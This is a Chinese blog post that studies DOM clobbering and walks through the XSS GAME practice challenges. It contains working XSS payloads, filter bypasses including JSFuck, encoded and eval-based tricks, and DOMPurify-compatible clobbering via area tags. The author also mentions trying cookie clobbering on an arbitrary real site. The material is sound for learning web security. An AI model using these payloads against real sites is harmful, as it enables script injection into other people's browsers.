---
title: dom-clobbering学习+XSS GAME简单题
date: 2023-12-03 12:00:00
categories: 日常学习
tags:
  - XSS
  - 日常学习
---

> 好久没学习新知识了，这次来学习下dom-clobbering。正好S&P发了篇关于dom-clobbering的顶会，也顺带看看。不过看顶会前还是要通过实践学习一下DOM破坏的原理。

#### 标签属性引用

先来看一个例子：

```html
<html>
    <head>
        <form id="squirt1e"></form>
        <form name="squirtle"></form>
        <script>
            console.log(squirt1e);
            console.log(squirtle);
            console.log(document.squirt1e);
            console.log(document.squirtle);
            console.log(window.squirt1e);
            console.log(window.squirtle);
        </script>
    </head>
</html>
```

两个`form`表单，其中使用`document`对象是无法访问`id`属性的。其他的无论是直接输出`squirt1e`还是通过`window`引用都是可以的。

![1701500207047](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701500207047.png)

而`object`标签却可以被`document`引用。

```html
    <object id="jieni"></object>
    <object name="jieni123"></object>
    <script>
        console.log(jieni);
        console.log(jieni123);
        console.log(document.jieni);
        console.log(document.jieni123);
        console.log(window.jieni);
        console.log(window.jieni123);
    </script>
```

![1701500511974](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701500511974.png)

#### cookie覆盖

```
document.cookie
var div=document.createElement('div')
div.innerHTML='<img name=cookie>'
document.body.appendChild(div)
```

创建一个`img`标签`name`为`cookie`。因为我们是通过`document.cookie`来获取当前页面的`cookie`的，通过属性引用的特性来覆盖掉`document.cookie`。

![1701501208880](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701501208880.png)

我随便找了个站点，试了试还真能覆盖。

![image-20231202152905362](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/image-20231202152905362.png)

#### 覆盖函数

都能覆盖变量，那肯定能覆盖函数了。

```html
<html>
    <head>

        <form name="body">
            <img id="appendChild">
            </img>
        </form>
        <script>
            console.log(document.body.appendChild);
        </script>

    </head>
</html>
```

覆盖掉`appendChild`函数。

#### 利用toString

覆盖是覆盖了，但是覆盖个标签也没啥用。我们可以找到重写了`toString`方法的标签进行利用，这样就是字符串了。

```
Object.getOwnPropertyNames(window)
.filter(p => p.match(/Element$/))
.map(p => window[p])
.filter(p => p && p.prototype && p.prototype.toString 
!== Object.prototype.toString)
```

找到了a以及area标签。

![1701505033603](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701505033603.png)

`alert`会把参数转成字符串。

```html
<html>
    <head>
        <area id="test" href="mailto:alert(123)"></area>
        <script>
            console.log(test.toString());
            alert(test);
        </script>
    </head>
</html>
```

![1701505833826](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701505833826.png)

#### 集合取值

看到这里的同学可能会有一些想法，比如这种嵌套标签是否也可以打。

```html
<html>
    <head>
        <form name="x">
            <area id="abcd" href="aaaa:123123"></area>
        </form>
        <script>
            console.log(x);
            alert(x.abcd);
        </script>
    </head>
</html>
```

实际上这样是不行的

![1701506583040](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701506583040.png)

细心的小伙伴发现我在覆盖函数中用到了这样的嵌套方式。但是我尝试了几个标签发现只有`img`才可以取到值，这正是后面层级关系提取到的一种情况。而能够利用`toString`的`a,area`都不可以通过这种方式取值。

```html
<html>
    <head>

        <form name="body">
            <img id="appendChild">
            </img>
        </form>
        <script>
            console.log(document.body.appendChild);
        </script>

    </head>
</html>
```

而通过构造两个`id`相同的嵌套标签，制作成集合的形式，再通过`name`来进行取值是能够取到的。

```html
<html>
    <head>
        <form id="abcd">
            <area id="abcd" name="squirt1e" href="aaaa:123123"></area>
        </form>
        <script>
            console.log(abcd);
            alert(abcd.squirt1e);
        </script>
    </head>
</html>
```

![](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701506974932.png)

#### 层级关系取值

用这个脚本，思路就是遍历标签，看哪个标签层级组合能通过`a.b`的形式取到值。

```html
<html>
    <head>
    </head>
    <body>
        <a>123</a>
        <script>
            html=['p', 'hr', 'pre', 'blockquote', 'ol', 'ul', 'li', 'dl', 'dt', 'dd', 'figure', 'figcaption', 'div', 'a', 'em', 'strong', 'small', 's', 'cite', 'q', 'dfn', 'abbr', 'data', 'time', 'code', 'var', 'samp', 'kbd', 'sub', 'i', 'b', 'u', 'mark', 'ruby', 'rt', 'rp', 'bdi', 'bdo', 'span', 'br', 'wbr', 'ins', 'del', 'img', 'iframe', 'embed', 'object', 'param', 'video', 'audio', 'source', 'track', 'canvas', 'map', 'area', 'svg', 'math', 'table', 'caption', 'colgroup', 'col', 'tbody', 'thead', 'tfoot', 'tr', 'td', 'th', 'form', 'fieldset', 'legend', 'label', 'input', 'button', 'select', 'datalist', 'optgroup', 'option', 'textarea', 'keygen', 'output', 'progress', 'meter', 'details', 'summary', 'menuitem', 'menu']
            div=document.createElement('div'); 
            for(var i=0;i<html.length;i++){
                for(var j=0;j<html.length;j++) {
                    div.innerHTML='<'+html[i]+' id=element1>'+'<'+html[j]+' id=element2>';
                    // console.log(div);
                    document.body.appendChild(div);
                    if(window.element1 && element1.element2){ 
                        console.log(html[i]+','+html[j]);
                    }
                    document.body.removeChild(div);
                }
            }
        </script>
    </body>
</html>
```

输出了这些。

![1701530292509](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701530292509.png)

比如这样就能取到值。

```
<html>
    <head>
    </head>
    <body>
        <a>123</a>
        <form id ="a">
            <select id ="b">c</select>
        </form>
        <script>
            console.log(a.b);
        </script>
    </body>
</html>
```

#### 层级+ 集合取值三层取值

就是两者的结合

```html
<html>
    <head>
    </head>
    <body>
        <form id="x" name="y"><textarea id=z>I've been clobbered</textarea></form>
        <form id="x"></form>
        <script> 
            alert(x.y.z.value);
        </script>
    </body>
</html>
```

#### 自定义属性取值（还不是很理解）

上述例子中提到的许多属性都是由`name,id`这种属性来进行引用的。接下来让我们来找找别的属性能否直接引用。

这部分应该就是扩充利用面。

```html
<html>
    <head>

    </head>
    <body>
        <script>
            html=HTML elements array
            var props=[];
            for(i=0;i<html.length;i++){
                obj = document.createElement(html[i]);
                for(prop in obj) {
                    try {
                        if(typeof obj[prop] === 'string') {
                        document.body.innerHTML = '<'+html[i]+' id=x '+prop+'="ddd"></'+html[i]+'>';
                        // console.log(1);
                        if(document.getElementById('x')[prop] == "ddd") {
                            // console.log(123);
                            props.push(html[i]+':'+prop);
                        }
                    }
                    }catch(eee){}
                }
            }
            console.log([...new Set(props)].join('\n'));
        </script>
    </body>
</html>
```

输出了有九百多条。

![1701589219643](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701589219643.png)

比如这样

```
var div=document.createElement('div')
div.innerHTML='<a id="test" ping=123>'
document.body.appendChild(div)
```

![1701589439645](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701589439645.png)

这部分还有个`nb`的操作就是`a`标签的`username`和`password`属性，他们是`a`标签的节点属性并不是`html`中定义的属性，这两个属性可以通过`url`的中的`username`字段和`password`字段提供，但是因为是`ftp`协议，所以需要补上`@`。当然，`http`协议也可以通过这样来取值。

```html
<a id=x href="ftp:Clobbered-username:Clobbered-Password@a"></a>
<script>     
    console.log(x.username); //Clobbered-username
    console.log(x.password); //Clobbered-password
</script>
```

需要注意的是，如果我们直接通过toString函数将dom转换为字符串他的href是经过url编码的，不过我们可以通过一个不存在的协议绕过abc:<>：

```html
<a id=x href="abc:<>"></a>
<script>     
    alert(x); //abc:<>
</script>
```

#### 三级以上取值

```
<iframe name=a srcdoc="
<iframe srcdoc='<a id=c name=d href=cid:Clobbered>test</a><a id=c>' name=b>"></iframe>
<script>setTimeout(()=>alert(a.b.c.d),500)</script>
```

上面用了`setTimeout`设置定时器，以保证`iframe`框架的加载完成。可以利用`style/link`来加载外部样式表来造成延迟：

```html
<iframe name=a srcdoc="
<iframe srcdoc='<a id=c name=d href=cid:Clobbered>test</a><a id=c>' name=b>"></iframe>
<style>@import '//portswigger.net';</style>
<script>
alert(a.b.c.d)
</script>
```

#### XSS GAME

> 这个靶场有些`dom`破坏题，直接刷一下把。

##### Ma Spaghet!

直接标签闭合后面的脏字符。

```html
<img src=1 onerror="alert(1337)"/>
```

##### Jeffff

```html
<h2 id="maname"></h2>
<script>
    let jeff = (new URL(location).searchParams.get('jeff') || "JEFFF")
    let ma = ""
    eval(`ma = "Ma name ${jeff}"`)
    setTimeout(_ => {
        maname.innerText = ma
    }, 1000)
</script>
```

因为这里直接用了`eval`执行`js`，那么直接闭合引号打个`alert`就好了

```html
?jeff=";alert(1337);"
```

##### Ugandan Knuckles

```html
<div id="uganda"></div>
<script>
    let wey = (new URL(location).searchParams.get('wey') || "do you know da wey?");
    wey = wey.replace(/[<>]/g, '')
    uganda.innerHTML = `<input type="text" placeholder="${wey}" class="form-control">`
</script>
```

过滤了尖括号，貌似没办法逃逸，只能用`autofocus+onfocus`来打个`xss`了，值得注意的是处理完后面会有些奇怪的脏字符导致执行`xss`失败，所以后面给了个`href`。

```html
?wey="autofocus onfocus=alert(1337) href="#
```

##### Ricardo Milos

```html
<form id="ricardo" method="GET">
    <input name="milos" type="text" class="form-control" placeholder="True" value="True">
</form>
<script>
    ricardo.action = (new URL(location).searchParams.get('ricardo') || '#')
    setTimeout(_ => {
        ricardo.submit()
    }, 2000)
</script>
```

这里`form的action`是可控的，其实就是指定一个`url`。那么用伪协议即可。

```
?ricardo=javascript:alert(1337)
```

##### Ah That’s Hawt

```html
<h2 id="will"></h2>
<script>
    smith = (new URL(location).searchParams.get('markassbrownlee') || "Ah That's Hawt")
    smith = smith.replace(/[\(\`\)\\]/g, '')
    will.innerHTML = smith
</script>
```

这里主要是过滤了括号，用html实体编码绕过即可。

```
alert(1337)
<========================================>
&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#51;&#51;&#55;&#41;
<========================================>
<svg onload="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#51;&#51;&#55;&#41;">
<========================================>
%3Csvg%20onload%3D%22%26%2397%3B%26%23108%3B%26%23101%3B%26%23114%3B%26%23116%3B%26%2340%3B%26%2349%3B%26%2351%3B%26%2351%3B%26%2355%3B%26%2341%3B%22%3E
```

##### Ligma

```html
balls = (new URL(location).searchParams.get('balls') || "Ninja has Ligma")
balls = balls.replace(/[A-Za-z0-9]/g, '')
eval(balls)
```

过滤了大小写字母数字。是个`eval`直接用`jsfuck`绕过就好了，注意因为有些二义性字符要`url`编码。

```js
[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]][([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]((!![]+[])[+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+([][[]]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+!+[]]+(+[![]]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]+(+(!+[]+!+[]+!+[]+[+!+[]]))[(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([]+[])[([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]][([][[]]+[])[+!+[]]+(![]+[])[+!+[]]+((+[])[([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]+[])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]]](!+[]+!+[]+!+[]+[!+[]+!+[]])+(![]+[])[+!+[]]+(![]+[])[!+[]+!+[]])()((![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]+(!![]+[])[+[]]+([][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]+[])[+!+[]+[!+[]+!+[]+!+[]]]+[+!+[]]+[!+[]+!+[]+!+[]]+[!+[]+!+[]+!+[]]+[!+[]+!+[]+!+[]+!+[]+!+[]+!+[]+!+[]]+([+[]]+![]+[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]])[!+[]+!+[]+[+[]]])
```

##### Mafia

```html
mafia = (new URL(location).searchParams.get('mafia') || '1+1')
mafia = mafia.slice(0, 50)
mafia = mafia.replace(/[\`\'\"\+\-\!\\\[\]]/gi, '_')
mafia = mafia.replace(/alert/g, '_')
eval(mafia)
```

过滤`alert`，又因为过滤了`" '` 等表示字符串的标识，感觉没法用`atob`这种编解码绕？用`prompt`倒是可以但是要求用`alert`。

照抄答案好了。

绕过方法:

1.  定义匿名函数，利用匿名函数的参数构造payload，同时使用正则表达式来绕过alert字符串的检测。
2.  利用数字和字符串之间的互相转换，来绕过针对alert的检测。
3.  在URL地址后面加上#${payload}，然后通过location.hash.slice(1)来获取payload，也能做到绕过检测。

构造payload：

```
// 匿名函数
?mafia=Function(/ALERT(1337)/.source.toLowerCase())()
// 数字转字符串，将30进制的数字8680439转换成字符串，就是alert
?mafia=eval(8680439..toString(30))(1337)
// 在URL后面加上 #alert(1337)
?mafia=eval(location.hash.slice(1))#alert(1337)
```

第三个解法有点意思。通过`location.hash`获取`#`后的字符，但是`html`是不会取`#`后面作为参数的，因此这样也能绕过检测。

##### Ok, Boomer（DOM破坏）

```html
<h2 id="boomer">Ok, Boomer.</h2>
<script>
    boomer.innerHTML = DOMPurify.sanitize(new URL(location).searchParams.get('boomer') || "Ok, Boomer")
    setTimeout(ok, 2000)
</script>
```

终于到`dom`破坏了。

用前面的`area`标签`toString`的特性即可赋值`ok`，因为`setTimeout`会自动执行`toString`方法。很容易就能构造出这样的形式。

```
<area id=ok href="javascript:alert(1337)">
```

这里需要注意的是`href`的值要遵守`protocol:uri`的格式，不遵守的话就成这样了：

![1701598173523](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701598173523.png)

然而这样是不行的，因为这里经过了`DOMPurify.sanitize`过滤。我们可以看`DOM purify`的源码([https://github.com/cure53/DOMPurify/blob/main/src/regexp.js)。](https://github.com/cure53/DOMPurify/blob/main/src/regexp.js\)%E3%80%82)

这里设定了白名单协议。

```
export const IS_ALLOWED_URI = seal(
  /^(?:(?:(?:f|ht)tps?|mailto|tel|callto|sms|cid|xmpp):|[^a-z]|[a-z+.\-]+(?:[^a-z+.\-:]|$))/i // eslint-disable-line no-useless-escape
);
```

可以用到的协议。

![1701598575781](https://squirt1e.oss-cn-beijing.aliyuncs.com/blog/1701598575781.png)

这里试了几个，这些是能打通的。

```
<area id=ok href="xmpp:alert(1)">
<area id=ok href="cid:alert(1)">
<area id=ok href="mailto:alert(1)">
<area id=ok href="callto:alert(1)">
<area id=ok href="tel:alert(1)">
```
